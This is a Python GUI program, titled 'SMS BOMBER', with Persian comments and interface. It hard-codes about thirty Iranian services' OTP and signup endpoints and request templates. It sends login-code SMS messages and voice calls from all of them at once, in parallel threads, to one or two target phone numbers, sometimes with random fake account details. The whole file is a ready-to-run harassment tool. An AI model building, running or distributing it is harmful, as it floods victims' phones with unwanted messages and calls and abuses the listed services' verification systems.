# ---------------------------------------------------
# ---      ابزار ارسال کد ورود و اتوماسیون      ---
# برنامه‌نویس: Midas_ir
# تلگرام: @Midas_ir
# توسعه داده شده با همکاری هوش مصنوعی Gemini گوگل
# ---------------------------------------------------

import tkinter as tk
from tkinter import scrolledtext, messagebox
import ttkbootstrap as ttk
import requests
import json
import threading
import random
import string
from datetime import datetime

SERVICES = {
    "sabzlearn": {"name": "سبزلرن", "method": "POST", "validation_enabled": False, "content_type": "form-data", "generates_data": True, "url": "https://sabzlearn.ir/wp-admin/admin-ajax.php", "payload_template": {"action": "sthe_signup_otp", "username": "{random_username}", "phone": "{phone_number}", "email": "{random_email}", "pass": "2021amir"}},
    "abantether": {"name": "آبان تتر", "method": "POST", "validation_enabled": False, "url": "https://api.abantether.com/api/v2/auths/register/phone/send", "payload_template": '{{"phone_number": "{phone_number}"}}'},
    "aparat_sms": {"name": "آپارات (پیامک)", "method": "POST", "validation_enabled": False, "url": "https://www.aparat.com/api/fa/v1/user/Authenticate/signup_step1?callbackType=postmessage&origin=https%3A%2F%2Fwww.aparat.com", "payload_template": '{{"account": "{phone_number}"}}'},
    "aparat_call": {"name": "آپارات (تماس)", "method": "POST", "validation_enabled": False, "url": "https://www.aparat.com/api/fa/v1/user/Authenticate/signup_step1?callbackType=postmessage&origin=https%3A%2F%2Fwww.aparat.com", "payload_template": '{{"account": "{phone_number}", "codepass_type": "otp", "otp_type": "call"}}'},
    "balad": {"name": "بلد", "method": "POST", "validation_enabled": False, "url": "https://account.api.balad.ir/api/web/auth/login/", "payload_template": '{{"phone_number": "{phone_number}", "os_type": "WEB"}}'},
    "banimode": {"name": "بانی مد", "method": "POST", "validation_enabled": False, "url": "https://mobapi.banimode.com/api/v2/auth/request", "payload_template": '{{"phone": "{phone_number}"}}'},
    "basalam": {"name": "باسلام", "method": "POST", "validation_enabled": False, "url": "https://auth.basalam.com/otp/request", "payload_template": '{{"mobile": "{phone_number}"}}'},
    "bimebazar_sms": {"name": "بیمه بازار (پیامک)", "method": "POST", "validation_enabled": False, "url": "https://bimebazar.com/accounts/api/login_sec/", "payload_template": '{{"type": "sms", "username": "{phone_number}"}}'},
    "bimebazar_call": {"name": "بیمه بازار (تماس)", "method": "POST", "validation_enabled": False, "url": "https://bimebazar.com/accounts/api/login_sec/", "payload_template": '{{"type": "call", "username": "{phone_number}"}}'},
    "cafebazaar": {"name": "کافه‌بازار", "method": "POST", "validation_enabled": False, "url": "https://api.cafebazaar.ir/rest-v1/process/GetOtpTokenRequest", "payload_template": '{{"properties": {{"language": 2, "clientID": "thoygspdlpa8egk8ayn3ovtho5laran0", "clientVersion": "web", "deviceID": "thoygspdlpa8egk8ayn3ovtho5laran0"}}, "singleRequest": {{"getOtpTokenRequest": {{"username": "{phone_number}"}}}}}}', "phone_format": "98"},
    "cinematicket": {"name": "سینماتیکت", "method": "POST", "validation_enabled": False, "url": "https://cinematicket.org/api/v1/users/signup", "payload_template": '{{"phone_number": "{phone_number}", "recaptcha": "test"}}'},
    "digikala": { "name": "دیجی‌کالا", "method": "POST", "validation_enabled": False, "url": "https://api.digikala.com/v1/user/login-register/", "payload_template": '{{"username": "{phone_number}"}}'},
    "divar": { "name": "دیوار", "method": "POST", "validation_enabled": False, "url": "https://api.divar.ir/v5/auth/authenticate", "payload_template": '{{"phone": "{phone_number}"}}'},
    "fidibo": {"name": "فیدیبو", "method": "POST", "validation_enabled": False, "url": "https://api.fidibo.com/identity/login/prepare", "payload_template": '{{"username": "{phone_number}"}}', "phone_format": "98-", "headers": {"device-uuid": "f4de1990-9f87-11f0-a21e-131fc7765843"}},
    "filimo": {"name": "فیلیمو", "method": "POST", "validation_enabled": False, "url": "https://www.filimo.com/api/fa/v1/user/Login/request", "payload_template": '{{"account": "{phone_number}"}}'},
    "ino": { "name": "آینو (ino.school)", "method": "GET", "validation_enabled": False, "url_template": "https://ino.school/api-v2/accounts/auth/login-otp?phoneNumber={phone_number}"},
    "khanoumi": {"name": "خانومی", "method": "POST", "validation_enabled": False, "content_type": "form-data", "url": "https://accounts.khanoumi.com/api/nim/v1/account/login/init", "payload_template": {"applicationId": "b92fdd0f-a44d-4fcc-a2db-6d955cce2f5e", "loginIdentifier": "{phone_number}", "loginSchemeName": "sms"}},
    "namava": {"name": "نماوا", "method": "POST", "validation_enabled": False, "url": "https://api.namava.ir/api/v1.0/accounts/login-by-phone", "payload_template": '{{"UserName": "{phone_number}"}}', "phone_format": "plus98"},
    "nopshop": {"name": "NopShop", "method": "GET", "validation_enabled": False, "url_template": "https://nopshop.ir/Customer/ActivationCode?Username={phone_number}&returnUrl=%2Fproduct%2Fregister-and-login-using-mobilephone-number"},
    "okex": {"name": "اوکی اکس", "method": "POST", "validation_enabled": False, "requires_password": True, "url": "https://azapi.ok-ex.io/api/v1/users/register?lang=fa", "payload_template": '{{"email": "{phone_number}", "password": "{password}", "refer_code": "", "type": "mobile"}}'},
    "pindo": { "name": "پیندو", "method": "POST", "validation_enabled": False, "url": "https://api.pindo.ir/v1/user/login-register/", "payload_template": '{{"username": "{phone_number}"}}'},
    "sheypoor": {"name": "شیپور", "method": "POST", "validation_enabled": False, "url": "https://www.sheypoor.com/api/v10.0.0/auth/send", "payload_template": '{{"phone": "{phone_number}"}}', "headers": {"Origin": "https://www.sheypoor.com", "Referer": "https://www.sheypoor.com/"}},
    "sms_ir": {"name": "sms.ir", "method": "POST", "validation_enabled": False, "url": "https://appapi.sms.ir/api/app/auth/otp", "payload_template": '{{"isViaExternalLink": false, "mobile": "{phone_number}", "refCode": null}}'},
    "snapp_doctor": { "name": "اسنپ دکتر", "method": "GET", "validation_enabled": False, "url_template": "https://api.snapp.doctor/userauth/otp?mobile={phone_number}"},
    "snapp_link": { "name": "اسنپ (ارسال لینک)", "method": "POST", "validation_enabled": False, "url": "https://api.snapp.ir/api/v1/sms/link", "payload_template": '{{"phone": "{phone_number}"}}'},
    "snapp_market": { "name": "اسنپ مارکت", "method": "POST", "validation_enabled": False, "url_template": "https://api.snapp.market/mart/v1/user/loginMobileWithNoPass?cellphone={phone_number}", "payload_template": "{{}}"},
    "snappfood": {"name": "اسنپ‌فود", "method": "POST", "validation_enabled": False, "url": "https://snappfood.ir/mobile/api/v1/user/loginMobile", "payload_template": '{{"cellphone": "{phone_number}"}}'},
    "taaghche": {"name": "طاقچه", "method": "POST", "validation_enabled": True, "url": "https://gw.taaghche.com/v4/site/auth/login", "payload_template": '{{"contact": "{phone_number}"}}', "headers": {"Origin": "https://taaghche.com", "Referer": "https://taaghche.com/"}, "validation_url": "https://gw.taaghche.com/v4/site/auth/loginValidation", "validation_payload_template": '{{"contact": "{phone_number}", "code": "{otp_code}"}}'},
    "tapsi": { "name": "تپسی", "method": "POST", "validation_enabled": False, "url": "https://accounts-api.tapsi.ir/api/v1/sso-user/auth", "payload_template": '{{"phone_number": "{phone_number}", "selected_step_key": "PROMPT_FOR_SMS_CODE"}}', "headers": {"origin": "https://accounts.tapsi.ir", "referer": "https://accounts.tapsi.ir/"}},
    "telewebion": {"name": "تلوبیون", "method": "POST", "validation_enabled": False, "url": "https://gateway.telewebion.com/shenaseh/api/v2/auth/step-one", "payload_template": '{{"code": "{phone_code}", "phone": "{phone_body}", "smsStatus": "default"}}', "phone_format": "split_98"},
    "torob": { "name": "ترب", "method": "GET", "validation_enabled": False, "url_template": "https://api.torob.com/v4/user/phone/send-pin/?phone_number={phone_number}&source=next_desktop"}
}

class App:
    def __init__(self, root):
        self.root = root
        self.root.title(f"SMS BOMBER (نوشته شده توسط Midas_ir) - v1.0 | {len(SERVICES)} سرویس فعال")
        self.root.geometry("800x700")

        main_frame = ttk.Frame(self.root, padding="15")
        main_frame.pack(fill=tk.BOTH, expand=True)

        phone_frame = ttk.Labelframe(main_frame, text="مدیریت شماره‌ها", padding="10", bootstyle="info"); phone_frame.pack(fill="x", side="top", pady=(0, 10))
        self.phone_var = tk.StringVar(value="primary")
        ttk.Label(phone_frame, text=":شماره اصلی").pack(side="right"); self.primary_phone_entry = ttk.Entry(phone_frame, width=15, justify='right', font=("Tahoma", 10)); self.primary_phone_entry.pack(side="right", padx=5); ttk.Radiobutton(phone_frame, text="اصلی", variable=self.phone_var, value="primary", bootstyle="outline-toolbutton").pack(side="right")
        ttk.Label(phone_frame, text=":شماره دوم").pack(side="right", padx=(15, 0)); self.secondary_phone_entry = ttk.Entry(phone_frame, width=15, justify='right', font=("Tahoma", 10)); self.secondary_phone_entry.pack(side="right", padx=5); ttk.Radiobutton(phone_frame, text="دوم", variable=self.phone_var, value="secondary", bootstyle="outline-toolbutton").pack(side="right")
        
        input_frame = ttk.Labelframe(main_frame, text="مرحله ۱: ارسال درخواست", padding="10", bootstyle="info"); input_frame.pack(fill="x", side="top")
        service_names = [v['name'] for v in SERVICES.values()]
        self.service_combobox = ttk.Combobox(input_frame, values=sorted(service_names), state="readonly", justify='right'); self.service_combobox.pack(side="left", fill="x", expand=True, padx=5, pady=5); ttk.Label(input_frame, text=":انتخاب سرویس").pack(side="left")
        self.service_combobox.bind("<<ComboboxSelected>>", self.on_service_select)
        
        self.password_frame = ttk.Frame(input_frame)
        self.password_entry = ttk.Entry(self.password_frame, width=20, justify='right', show='*'); self.password_entry.pack(side="left", fill="x", expand=True, padx=(0,5)); ttk.Label(self.password_frame, text=":رمز عبور").pack(side="left")

        button_frame = ttk.Frame(main_frame, padding=(0, 10)); button_frame.pack(fill="x", side="top")
        self.send_button = ttk.Button(button_frame, text="ارسال درخواست", command=self.start_single_request, bootstyle="primary-outline"); self.send_button.pack(side="left", fill="x", expand=True, padx=(0, 5))
        self.send_all_button = ttk.Button(button_frame, text="💣 ارسال همگانی (انتخاب شده)", command=self.start_send_all_requests, bootstyle="success"); self.send_all_button.pack(side="left", fill="x", expand=True, padx=5)
        self.send_both_button = ttk.Button(button_frame, text="💣 ارسال همگانی (هر دو شماره)", command=self.start_send_all_both_numbers, bootstyle="danger"); self.send_both_button.pack(side="left", fill="x", expand=True, padx=(5,0))

        self.validation_frame = ttk.Labelframe(main_frame, text="مرحله ۲: تایید کد", padding="10", bootstyle="info")
        self.otp_entry = ttk.Entry(self.validation_frame, width=15, justify='center'); self.otp_entry.pack(side="right", fill="x", expand=True, padx=5, pady=5); ttk.Label(self.validation_frame, text=":کد دریافتی").pack(side="right")
        self.validate_button = ttk.Button(self.validation_frame, text="تایید نهایی", command=self.start_validation_request, bootstyle="info-outline"); self.validate_button.pack(side="left", padx=5, pady=5)

        self.copy_log_button = ttk.Button(main_frame, text="کپی کل لاگ", command=self.copy_log_to_clipboard, bootstyle="secondary-outline"); self.copy_log_button.pack(side="bottom", fill="x", pady=(10, 0))
        
        log_frame = ttk.Labelframe(main_frame, text="لاگ عملیات", padding="10", bootstyle="info"); log_frame.pack(side="bottom", fill="both", expand=True, pady=(10,0))
        self.log_text = scrolledtext.ScrolledText(log_frame, wrap=tk.WORD, state='disabled', font=('Courier New', 10), bg="#2B3E50", fg="white"); self.log_text.pack(fill="both", expand=True)
        self.log_text.tag_config('SUCCESS', foreground='#00BC8C'); self.log_text.tag_config('ERROR', foreground='#E74C3C'); self.log_text.tag_config('INFO', foreground='#3498DB'); self.log_text.tag_config('TIMESTAMP', foreground='#95A5A6')

        self.context_menu = tk.Menu(self.log_text, tearoff=0); self.context_menu.add_command(label="کپی", command=self.rc_copy_selection); self.context_menu.add_separator(); self.context_menu.add_command(label="انتخاب همه", command=self.rc_select_all)
        self.log_text.bind("<Button-3>", self.show_context_menu)
        
        self.active_threads = 0; self.lock = threading.Lock(); self.on_service_select(); self.update_log("برنامه آماده است.", "INFO")

    def update_log(self, message, tag='INFO'):
        timestamp = datetime.now().strftime("[%H:%M:%S] "); self.log_text.config(state='normal'); self.log_text.insert(tk.END, timestamp, 'TIMESTAMP'); self.log_text.insert(tk.END, f"{message}\n", tag); self.log_text.config(state='disabled'); self.log_text.see(tk.END)
        
    def validate_phone(self, phone_number, label):
        if not phone_number.isdigit() or len(phone_number) != 11: messagebox.showwarning("خطا", f"شماره موبایل '{label}' باید ۱۱ رقم باشد. ('{phone_number}') معتبر نیست."); return False
        return True

    def get_selected_phone(self):
        choice = self.phone_var.get(); phone, label = (self.primary_phone_entry.get(), "اصلی") if choice == "primary" else (self.secondary_phone_entry.get(), "دوم")
        if not self.validate_phone(phone, label): return None
        return phone

    def _send_all_worker(self, phone_number):
        self.update_log(f"--- شروع ارسال همگانی به شماره {phone_number} ---", "INFO")
        for key in sorted(SERVICES.keys()):
            if "غیرفعال" not in SERVICES[key]["name"]: self.run_in_thread(self.execute_request, key, phone_number)

    def start_send_all_both_numbers(self):
        self.log_text.config(state='normal'); self.log_text.delete('1.0', tk.END); self.log_text.config(state='disabled'); self.toggle_buttons(False)
        primary_phone = self.primary_phone_entry.get(); secondary_phone = self.secondary_phone_entry.get()
        p1_valid = self.validate_phone(primary_phone, "اصلی"); p2_valid = self.validate_phone(secondary_phone, "دوم")
        if p1_valid: self._send_all_worker(primary_phone)
        if p2_valid: self._send_all_worker(secondary_phone)
        if not p1_valid and not p2_valid: self.toggle_buttons(True); self.update_log("هیچ شماره معتبری برای ارسال وجود ندارد.", "ERROR")

    def start_send_all_requests(self):
        phone = self.get_selected_phone()
        if not phone: return
        self.log_text.config(state='normal'); self.log_text.delete('1.0', tk.END); self.log_text.config(state='disabled'); self.toggle_buttons(False)
        self._send_all_worker(phone)

    def get_login_code_message(self, service_key, phone_number):
        service_config = SERVICES[service_key]
        service_method = service_config.get("method", "POST").upper()
        content_type = service_config.get("content_type", "json")
        base_headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"}
        headers = {**base_headers, **service_config.get("headers", {})}
        
        format_args = {"phone_number": phone_number}
        if service_config.get("generates_data"):
            rand_str = ''.join(random.choices(string.ascii_lowercase + string.digits, k=8))
            format_args["random_username"] = rand_str
            format_args["random_email"] = f"{rand_str}@fakemail.com"

        phone_to_use = phone_number
        phone_format = service_config.get("phone_format")
        if phone_number.startswith('0'):
            if phone_format == "plus98": phone_to_use = "+98" + phone_number[1:]
            elif phone_format == "98": phone_to_use = "98" + phone_number[1:]
            elif phone_format == "98-": phone_to_use = "98-" + phone_number[1:]
        format_args["phone_number"] = phone_to_use
        
        if phone_format == "split_98" and phone_number.startswith('0'):
            format_args["phone_code"] = "98"; format_args["phone_body"] = phone_number[1:]
            
        try:
            response = None
            api_url = service_config.get('url') or service_config.get('url_template', '').format(**format_args)
            if service_method == "GET":
                response = requests.get(api_url, headers=headers, timeout=10)
            elif service_method == "POST":
                data_to_send = None
                if content_type == "json":
                    payload_str = service_config.get('payload_template', '{}')
                    format_args["password"] = self.password_entry.get() if service_config.get("requires_password") else ""
                    payload = json.loads(payload_str.format(**format_args)) if payload_str != '{}' else None
                    data_to_send = json.dumps(payload) if payload is not None else None
                    if data_to_send or payload_str == '{}': headers["Content-Type"] = "application/json;charset=UTF-8"
                elif content_type == "form-data":
                    payload_template = service_config.get('payload_template', {})
                    data_to_send = {k: v.format(**format_args) if isinstance(v, str) and "{" in v else v for k, v in payload_template.items()}
                response = requests.post(api_url, data=data_to_send, headers=headers, timeout=10)
            if response and response.status_code in [200, 201]: return f"✅ [{service_config['name']}] -> موفق.", "SUCCESS"
            else: status = response.status_code if response else 'N/A'; server_response = response.text.strip().replace("\n", "")[:100] if response else "No Response"; return f"❌ [{service_config['name']}] -> خطا (کد: {status}) | پاسخ: {server_response}", "ERROR"
        except requests.exceptions.RequestException: return f"❌ [{service_config['name']}] -> خطای شبکه.", "ERROR"
        except Exception as e: return f"❌ [{service_config['name']}] -> خطای نامشخص.", "ERROR"
        
    def on_service_select(self, event=None):
        service_name_fa = self.service_combobox.get(); service_key = next((key for key, val in SERVICES.items() if val['name'] == service_name_fa), None)
        if service_key and SERVICES[service_key].get("validation_enabled"): self.validation_frame.pack(fill="x", side="top", pady=10, before=self.copy_log_button)
        else: self.validation_frame.pack_forget()
        if service_key and SERVICES[service_key].get("requires_password"): self.password_frame.pack(fill="x", pady=5)
        else: self.password_frame.pack_forget()
    def toggle_buttons(self, enabled):
        state = "normal" if enabled else "disabled"
        self.send_button.config(state=state); self.send_all_button.config(state=state); self.validate_button.config(state=state); self.send_both_button.config(state=state)
    def copy_log_to_clipboard(self): self.root.clipboard_clear(); self.root.clipboard_append(self.log_text.get('1.0', tk.END)); self.update_log("پیام: کل محتوای لاگ در کلیپ‌بورد کپی شد.", "INFO")
    def run_in_thread(self, target_func, *args):
        with self.lock: self.active_threads += 1
        thread = threading.Thread(target=target_func, args=args); thread.daemon = True; thread.start()
    def start_single_request(self):
        phone = self.get_selected_phone()
        if not phone: return
        service_name_fa = self.service_combobox.get()
        if not service_name_fa: messagebox.showwarning("خطا", "لطفاً یک سرویس را انتخاب کنید."); return
        service_key = next((key for key, val in SERVICES.items() if val['name'] == service_name_fa), None)
        self.update_log(f"شروع ارسال تکی به: {service_name_fa}...", "INFO"); self.toggle_buttons(False); self.run_in_thread(self.execute_request, service_key, phone)
    def start_validation_request(self):
        phone = self.get_selected_phone(); otp_code = self.otp_entry.get()
        if not phone or not otp_code.isdigit(): return
        service_key = next((k for k,v in SERVICES.items() if v['name']==self.service_combobox.get()), None)
        self.update_log(f"شروع تایید کد برای: {self.service_combobox.get()}...", "INFO"); self.toggle_buttons(False); self.run_in_thread(self.execute_validation, service_key, phone, otp_code)
    def execute_request(self, service_key, phone_number):
        result, tag = self.get_login_code_message(service_key, phone_number)
        self.root.after(0, self.update_log, result, tag)
        with self.lock:
            self.active_threads -= 1
            if self.active_threads == 0: self.root.after(0, self.toggle_buttons, True); self.root.after(0, self.update_log, "--- تمام عملیات به پایان رسید ---", "INFO")
    def execute_validation(self, service_key, phone, otp_code):
        result, tag = self.get_validation_message(service_key, phone, otp_code)
        self.root.after(0, self.update_log, result, tag); self.root.after(0, self.toggle_buttons, True)
    def get_validation_message(self, service_key, phone, otp_code):
        service_config = SERVICES[service_key]
        if not service_config.get("validation_enabled"): return f"قابلیت تایید برای '{service_config['name']}' تعریف نشده.", "ERROR"
        try:
            api_url = service_config['validation_url']; payload = json.loads(service_config['validation_payload_template'].format(phone_number=phone, otp_code=otp_code))
            headers = {"Content-Type": "application/json;charset=UTF-8", "User-Agent": "Mozilla/5.0 ...", **service_config.get("headers", {})}
            response = requests.post(api_url, data=json.dumps(payload), headers=headers, timeout=10)
            if response.status_code == 200: return f"✅ ورود به '{service_config['name']}' با موفقیت انجام شد!", "SUCCESS"
            else: server_response = response.text.strip().replace("\n", "")[:150]; return f"❌ تایید کد برای '{service_config['name']}' ناموفق بود (کد: {response.status_code}) | پاسخ: {server_response}", "ERROR"
        except requests.exceptions.RequestException: return f"❌ [{service_config['name']}] -> خطای شبکه در هنگام تایید.", "ERROR"
    def show_context_menu(self, event): self.context_menu.tk_popup(event.x_root, event.y_root)
    def rc_copy_selection(self):
        try: self.root.clipboard_clear(); self.root.clipboard_append(self.log_text.get(tk.SEL_FIRST, tk.SEL_LAST))
        except tk.TclError: pass
    def rc_select_all(self): self.log_text.tag_add(tk.SEL, "1.0", tk.END); self.log_text.mark_set(tk.INSERT, "1.0"); self.log_text.see(tk.INSERT); return 'break'

if __name__ == "__main__":
    root = ttk.Window(themename="superhero")
    app = App(root)
    root.mainloop()